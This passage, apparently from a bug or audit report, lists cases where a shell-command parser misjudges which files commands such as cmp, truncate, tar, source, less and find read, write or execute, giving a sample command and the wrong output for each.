7. D2.19 `-i` precedence bug: `cmp -i 5 a.bin b.bin` -> writes a.bin and b.bin (cmp only reads).
8. D2.42 truncate -r: `truncate -r ref.txt log.txt` -> writes ref.txt (only its size is looked at).
9. D2.43 tar old style: `tar --diff -f a.tar src` -> writes a.tar; `tar cTf list.txt out.tar` -> writes list.txt, reads out.tar.
10. D2.47 source/.: `source -p lib env.sh` -> executed lib; `. env.sh` -> executed ./env.sh though the shell searches PATH first.
11. D3.2 glob filter ignores quoting: `cat '[id].tsx'`, `echo hi > 'a{1}.txt'` -> skipped as glob.
12. D3.3 is_pathish: `cat 'my notes.txt'`, `cat 'notes!.txt'`, `cat -- -notes.txt`, `ls .`, `find . -name x`, `cd ..` -> dropped / cwd unknown.

(12 numbered items cover the 13 CONTRADICTED rows: D1.12 and D1.52 are one item.)

Other notable PARTLY findings with wrong output: value options unknown to the reader are taken as files:
`less -p foo notes.txt` (reads foo), `less +F log.txt` (reads +F), `bat -l py a.txt` (reads py), `tac -s sep a.txt`
(reads sep), `md5 -s hello` (reads hello), `perl -I lib script.pl` (executed lib), `gawk -i lib.awk '{print}' data.csv`;
GNU `--reference=` drops the first file for chmod/chown; `find -D tree src` and `find -O3 src` lose the start point;
`tar --delete -f a.tar notes` and `tar -A` draw the archive as read; `tar -cf out.tar -C src a.txt` reads a.txt from
the wrong folder.
